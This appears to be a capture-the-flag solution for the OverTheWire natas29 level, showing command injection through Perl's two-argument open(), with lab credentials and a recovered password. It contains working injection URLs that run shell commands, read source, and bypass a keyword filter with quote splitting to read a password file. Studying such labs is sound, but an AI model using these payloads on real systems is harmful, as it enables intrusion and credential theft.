INSTRUCTION:

http://natas29.natas.labs.overthewire.org
username: natas29   password: airooCaiseiyee8he8xongien9euhe8b
A page about "OverТheWire history" with a dropdown that loads text via ?file=... NOTE: the backend is now PERL (index.pl), not php. Goal: natas30 password.

SOLUTION:

the url is index.pl?file=something and it prints the contents of a file. perl + file open + user input screams the classic perl 2-argument open() bug: open(FH, $file) where if $file begins or ends with a pipe "|", perl treats it as a COMMAND and runs it. so this is command injection through open().

confirm it executes commands:
  http://natas29.natas.labs.overthewire.org/index.pl?file=|%20echo%20a
-> it echoes "a". it runs my command. now read the source to understand the filter:
  http://natas29.natas.labs.overthewire.org/index.pl?file=|%20cat%20index.pl%00
(%00 null-terminates so any appended ".txt" is cut off.) the source shows it BLOCKS any input containing the word "natas". annoying, because the password file path is /etc/natas_webpass/natas30, which contains "natas" twice.

bypass: i break up the word "natas" with empty shell quotes so the FILTER (a literal string match) doesn't see "natas", but the SHELL collapses na""tas back into natas:
  http://natas29.natas.labs.overthewire.org/index.pl?file=|%20cat%20/etc/na%22%22tas_webpass/nat%22%22as30%00

the command runs and prints:
wie9iexae0Daihohv8vuu3cei9wahf0e

password for natas30:
wie9iexae0Daihohv8vuu3cei9wahf0e

KNOWLEDGE:

perl's 2-argument open(FH, $expr) is dangerous: a value like "| cmd" or "cmd |" makes perl execute cmd through the shell instead of opening a file. always use the 3-argument form open(FH, "<", $file) (explicit mode) to avoid it. the keyword filter ("contains natas") fails because the shell strips quotes: na""tas, na\tas, na'\''tas all reduce to natas after the shell parses them, but a naive string match doesn't. blacklisting words is brittle; the shell has too many ways to write the same command.
